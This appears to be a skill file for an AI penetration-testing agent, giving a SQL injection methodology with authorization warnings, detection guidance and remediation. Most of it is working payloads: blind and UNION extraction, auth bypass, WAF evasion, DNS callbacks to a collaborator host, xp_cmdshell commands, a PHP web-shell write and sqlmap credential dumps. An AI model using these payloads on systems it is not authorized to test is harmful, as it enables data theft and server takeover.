---
name: godmode-sqli
description: "SQL injection for authorized web and API testing: detect and exploit error-based, UNION, boolean/time-based blind, out-of-band (OAST), second-order, and stacked-query SQLi across MySQL/MariaDB, PostgreSQL, MSSQL, Oracle, and SQLite, plus NoSQL, ORM, GraphQL, and JSON-operator injection. Covers input-vector mapping, DBMS fingerprinting, schema/data extraction, authentication bypass, privilege escalation and RCE paths, WAF/filter bypass, and sqlmap/ghauri automation. Load when testing a parameter, header, cookie, JSON field, or API filter that may reach a database, or when triaging a suspected SQLi."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API"
severity: critical
difficulty: intermediate
triggers:
  - "sql injection"
  - "sqli"
  - "blind sql injection"
  - "union based injection"
  - "sqlmap"
  - "database injection"
  - "error based sqli"
  - "waf bypass sql"
tags:
  - injection
  - database
  - web
  - owasp-top-10
mitre:
  - T1190
cwe:
  - CWE-89
  - CWE-943
owasp:
  - "A03:2021"
  - "WSTG-INPV-05"
capec:
  - CAPEC-66
tools:
  - sqlmap
  - ghauri
  - burp-suite
  - interactsh
  - hashcat
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-waf-bypass
  - godmode-rce
  - godmode-graphql
  - godmode-api-security
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — SQL injection"
    url: "https://portswigger.net/web-security/sql-injection"
    kind: docs
  - title: "PortSwigger — SQL injection cheat sheet"
    url: "https://portswigger.net/web-security/sql-injection/cheat-sheet"
    kind: docs
  - title: "OWASP WSTG — Testing for SQL Injection (WSTG-INPV-05)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection"
    kind: standard
  - title: "PayloadsAllTheThings — SQL Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection"
    kind: research
  - title: "sqlmap — usage documentation"
    url: "https://github.com/sqlmapproject/sqlmap/wiki/Usage"
    kind: tool
  - title: "Claroty Team82 — JSON-based SQL injection WAF bypass"
    url: "https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf"
    date: "2022-12"
    kind: research
  - title: "HackTricks — SQL Injection"
    url: "https://book.hacktricks.xyz/pentesting-web/sql-injection"
    kind: research
---

# SQL Injection — Offensive Testing Methodology

SQL injection remains a top-impact web flaw: a single injectable parameter can mean full database read/write, auth bypass, and sometimes code execution on the DB host. Modern targets rarely show you a raw error, so blind and out-of-band techniques, plus WAF-aware encoding, are where real engagements are won.

> **Authorization:** Only test parameters within a written, authorized scope. Data extraction and especially write/stacked-query/RCE paths can affect production — gate destructive actions and prefer safe PoCs. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map every input that can reach a query** — URL params, POST body, JSON fields, cookies, headers (`User-Agent`, `Referer`, `X-Forwarded-For`), API filters/sort params, GraphQL args, WebSocket messages.
2. **Probe** each vector: break the query (`'`, `"`, backslash), then prove logic control (boolean true/false pair), then timing, then OAST.
3. **Fingerprint the DBMS** from errors, timing functions, string concat, and version queries.
4. **Enumerate** schema → tables → columns → data via the richest channel available (error > UNION > boolean > time > OOB).
5. **Escalate** where in scope: auth bypass, DB-user privilege, file read/write, and RCE primitives.
6. **Prove impact safely**, then write it up with remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

Catalog candidate sinks before firing payloads. Proxy the app through Burp and look for:

```text
# High-value vectors (anything reflected into a query)
?id=1            numeric context (often no quotes needed)
?name=foo        string context
?sort=col&order=asc   ORDER BY injection (column/keyword context)
Cookie: sess=...; tracking=...
Header: X-Forwarded-For, User-Agent, Referer
JSON: {"filter":{"status":"active"}}   # ORM/JSON operators
GraphQL: query { users(where:{name:"x"}) { id } }
```

Numeric vs. string context decides your payloads: numeric needs no quote to break out; string needs a matching `'`/`"`.

---

## Detection & Triage

Start low-noise. Confirm the vuln before heavy extraction.

### Break then confirm (the reliable sequence)

```sql
-- 1. break the query (look for error / behavior change)
'      "      \      `
-- 2. prove you control the boolean (identical page vs. different page)
' AND 1=1-- -        ' AND 1=2-- -
1 AND 1=1            1 AND 1=2          -- numeric context
-- 3. prove execution with timing (only if boolean is ambiguous)
'||(SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--  -- PostgreSQL
```

A clean true/false page difference (step 2) is stronger and quieter than timing. Use timing only when there's no visible differential, and keep delays short (2–5s) to avoid false positives from network jitter — repeat to confirm.

### Timing primitives per DBMS

```sql
-- MySQL/MariaDB
' OR SLEEP(5)-- -
' OR IF(1=1,SLEEP(5),0)-- -
-- PostgreSQL
'; SELECT pg_sleep(5)--
-- MSSQL
'; WAITFOR DELAY '0:0:5'--
-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
-- SQLite (no sleep; use heavy computation)
' AND 1=(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c LIMIT 10000000) SELECT COUNT(*) FROM c)-- -
```

### Out-of-band (OAST) — when blind is truly blind

Use when there's no differential and no reliable timing (e.g. async/queued queries). Trigger a DNS/HTTP callback to a collaborator (Burp Collaborator / interactsh):

```sql
-- MSSQL
'; EXEC master..xp_dirtree '\\<id>.oast.site\a'--
-- Oracle
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('<id>.oast.site')) IS NOT NULL--
-- PostgreSQL (needs privileges / extensions)
'; COPY (SELECT '') TO PROGRAM 'nslookup <id>.oast.site'--
-- MySQL (Windows, UNC path via LOAD_FILE)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.<id>.oast.site\\a'))-- -
```

---

## DBMS Fingerprinting

| Signal | MySQL | PostgreSQL | MSSQL | Oracle |
|---|---|---|---|---|
| String concat | `CONCAT()` / `' '` | `||` | `+` | `||` |
| Comment | `-- -`, `#`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--`, `/* */` |
| Version | `@@version` | `version()` | `@@version` | `banner FROM v$version` |
| Substring | `SUBSTRING()` | `SUBSTRING()` | `SUBSTRING()` | `SUBSTR()` |
| From no table | (optional) | (optional) | (optional) | `FROM dual` |
| Rows limit | `LIMIT n` | `LIMIT n` | `TOP n` / `OFFSET..FETCH` | `FETCH FIRST n ROWS` / `ROWNUM` |

---

## Exploitation

### UNION-based (fastest when output is reflected)

```sql
-- 1. find column count (increment until no error / page stabilizes)
' ORDER BY 1-- -   ' ORDER BY 2-- -   ...
' UNION SELECT NULL-- -    ' UNION SELECT NULL,NULL-- -   ...
-- 2. find a string-compatible column
' UNION SELECT 'a',NULL,NULL-- -
-- 3. pull data (MySQL example)
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables-- -
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT CONCAT(username,0x3a,password),NULL,NULL FROM users-- -
```

Oracle needs a `FROM`: `' UNION SELECT table_name,NULL FROM all_tables--`.

### Error-based (leak data inside error messages)

```sql
-- MySQL (extractvalue / updatexml)
' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -
-- PostgreSQL (cast error)
' AND 1=CAST((SELECT version()) AS int)-- -
-- MSSQL (conversion error)
' AND 1=CONVERT(int,(SELECT @@version))-- -
```

### Boolean/time-based blind (extract one bit at a time)

```sql
-- confirm first char of a value; binary-search the ASCII code
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')>'m'-- -
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64-- -
```

Automate the bit-banging — don't do it by hand (see sqlmap below).

### Second-order SQLi

Payload is stored on one request (e.g. registration `username = admin'-- -`) and executes when a *different* code path later uses it unsanitized (profile update, password reset). Test by injecting into stored fields and watching downstream features. sqlmap: `--second-url` / `--second-req`.

### Authentication bypass

```sql
' OR 1=1-- -
admin'-- -
admin'/*
' OR '1'='1'-- -       -- when the app string-concats username/password into the query
```

### Stacked queries & escalation (high-impact — gate it)

```sql
-- MSSQL: enable and run OS commands (if xp_cmdshell available + privileges)
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--
-- PostgreSQL: file write / COPY ... TO PROGRAM (superuser)
'; COPY (SELECT 'pwn') TO PROGRAM 'id'--
-- MySQL: file read/write (FILE priv, secure_file_priv permitting)
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
' UNION SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/s.php'-- -
```

RCE/file-write is destructive and often out of a report's safe scope — see `godmode-rce` and get explicit approval first.

### NoSQL, ORM, GraphQL, JSON

```text
# MongoDB operator injection (JSON body)
{"username":"admin","password":{"$ne":null}}
{"username":{"$regex":"^a"},"password":{"$ne":1}}
# ORM leak (e.g. mass-assignable filter reaching the query builder)
?filter[role][$ne]=user
# GraphQL arg reaching a raw query — treat the arg as a normal SQLi sink
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2022-12 | **JSON-based SQLi WAF bypass** — wrap payloads in JSON syntax (`'{"a":"b"}'`, JSON operators `->`, `->>`, `@>`) that the DB parses but many WAFs don't normalize | PostgreSQL, MySQL, MSSQL, SQLite behind signature WAFs | Claroty Team82 research — bypassed 5 major WAFs |
| ongoing | **Single-packet / batched sync** to win SQLi-adjacent races | HTTP/2 targets | pair with `godmode-race-condition` |
| ongoing | **ORM / query-builder injection** via nested filter operators and raw-fragment APIs | Prisma/Sequelize/Hibernate/Django `extra()`/`.raw()` | audit any raw-SQL escape hatch |

Before reporting a CVE-specific vector, verify the CVE number and affected versions against the vendor advisory — do not cite from memory.

---

## Payload Arsenal

The curated payloads above cover the common path. The **full, copy-paste arsenal** — every DBMS variant for detection, time/boolean/error/UNION extraction, auth bypass, NoSQL/ORM operator injection, stacked-query escalation, and per-DBMS data/hash targets — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it when you need the exhaustive set for a specific DBMS/context.

## WAF / Filter / Defense Bypass

```sql
-- whitespace alternatives
'/**/OR/**/1=1-- -      'OR(1)=(1)-- -      '%0aOR%0a1=1-- -
-- case / inline comments to split keywords
'UnIoN/**/SeLeCt/**/1-- -      '/*!50000UNION*/ SELECT 1-- -   (MySQL versioned comment)
-- encoding
%27%20OR%201=1   (URL)     double-URL-encode behind some proxies
-- keyword-strip resilience (SELSELECTECT survives naive one-pass removal)
'UNIOUNIONN SELSELECTECT 1-- -
-- JSON wrapping (see Team82 above) to dodge signature engines
```

The **full bypass playbook** — whitespace/keyword/encoding/logical/JSON bypasses, HTTP-layer tricks, origin-IP discovery, and the matching sqlmap tamper sets, each tied to the defense it defeats — is in [`bypasses.md`](bypasses.md). Cross-surface WAF evasion lives in `godmode-waf-bypass`. Always fingerprint the WAF (`wafw00f`) and craft against observed behavior, not a generic list.

---

## Proving Impact (Safe PoC)

- Prefer reading a **non-sensitive, verifiable fact**: `@@version`, `current_user`, `database()`, row count of a benign table.
- For data exposure, extract a single planted canary or the schema (table/column names) rather than dumping customer PII.
- Screenshot the request/response and the extracted value with a timestamp. Never run write/DROP/RCE payloads to "prove it" unless explicitly authorized.

## sqlmap / ghauri automation

```bash
# capture the exact request in Burp, save to req.txt, then:
sqlmap -r req.txt --batch --risk=2 --level=3 --dbms=postgresql \
       --technique=BEUST --threads=5 --banner --current-user --current-db
# enumerate then target
sqlmap -r req.txt --batch --tables -D appdb
sqlmap -r req.txt --batch --dump -D appdb -T users -C username,password
# through Burp proxy / with WAF tamper scripts
sqlmap -r req.txt --proxy=http://127.0.0.1:8080 --tamper=space2comment,between
# second-order
sqlmap -r req.txt --second-req=profile.txt --batch
# ghauri (fast blind alternative)
ghauri -r req.txt --dbs --batch
```

Keep `--risk`/`--level` proportionate to scope; high risk enables stacked/time-heavy tests that add load.

---

## Detection / Defender View

- **In logs:** quote characters, SQL keywords and comment sequences in parameters; bursts of near-identical requests with incrementing offsets (blind extraction); repeated `SLEEP`/`pg_sleep`/`WAITFOR` → response-time spikes; DNS lookups to unfamiliar domains (OAST); `xp_cmdshell`/`COPY ... TO PROGRAM` in DB audit logs.
- **Signatures/queries:** WAF rules (OWASP CRS 942xxx) on SQLi patterns; DB audit for `UNION SELECT`, `information_schema` access from the app account, use of `LOAD_FILE`/`INTO OUTFILE`, privilege changes (`sp_configure`).
- **Hunt:** app-DB account suddenly reading `information_schema`/`pg_catalog`, abnormal query latency distribution, errors containing SQL syntax surfacing to users.

## Remediation

- **Parameterized queries / prepared statements everywhere** — the only robust fix. Never build SQL by string concatenation.
- **ORM safely:** avoid raw-SQL escape hatches (`.raw()`, `extra()`, string fragments); validate operator/filter keys against an allowlist.
- **Least privilege:** the app's DB account should not be `superuser`/`sa`, nor have `FILE`/`xp_cmdshell`; disable dangerous features (`xp_cmdshell`, `COPY ... TO PROGRAM`, `LOAD_FILE` via `secure_file_priv`).
- **Allowlist** for non-parameterizable positions (column/table names, `ORDER BY`) — map user input to a fixed set.
- **Defense in depth:** WAF (as a speed bump, not the fix), generic error pages, and DB query/anomaly monitoring.

## Engagement Cheatsheet

```bash
# 1. break + confirm
'  →  ' AND 1=1-- -  vs  ' AND 1=2-- -
# 2. timing fallback
' OR SLEEP(5)-- -   (MySQL)   '; WAITFOR DELAY '0:0:5'--  (MSSQL)
# 3. fingerprint
@@version | version() | banner FROM v$version
# 4. automate safely
sqlmap -r req.txt --batch --level=3 --risk=2 --banner --current-user --dbs
# 5. prove impact with a safe read, screenshot, write up with remediation
```

## Pitfalls & OPSEC

- Time-based tests give false positives on jittery networks — repeat and compare against a 0s baseline.
- Comment style matters: `-- ` needs a trailing space; `-- -` is the safe form; `#` is MySQL-only and must be URL-encoded (`%23`).
- WAFs may block on first signature — fingerprint the WAF and craft, don't spray.
- Stacked queries aren't supported by every driver/DBMS (classic PHP+MySQL often disallows them) — don't assume.
- Heavy sqlmap runs generate load and logs; align `--level/--risk/--threads` with the rules of engagement.

## Key References

- CWE-89 (SQLi), CWE-943 (improper neutralization in data query logic); OWASP A03:2021; WSTG-INPV-05; CAPEC-66; ATT&CK T1190.
- PortSwigger Web Security Academy — SQL injection, and the SQLi cheat sheet — https://portswigger.net/web-security/sql-injection
- OWASP WSTG — Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/
- PayloadsAllTheThings — SQL Injection — https://github.com/swisskyrepo/PayloadsAllTheThings
- sqlmap usage — https://github.com/sqlmapproject/sqlmap/wiki/Usage
- Claroty Team82 — JSON-based SQLi WAF bypass (2022) — https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf
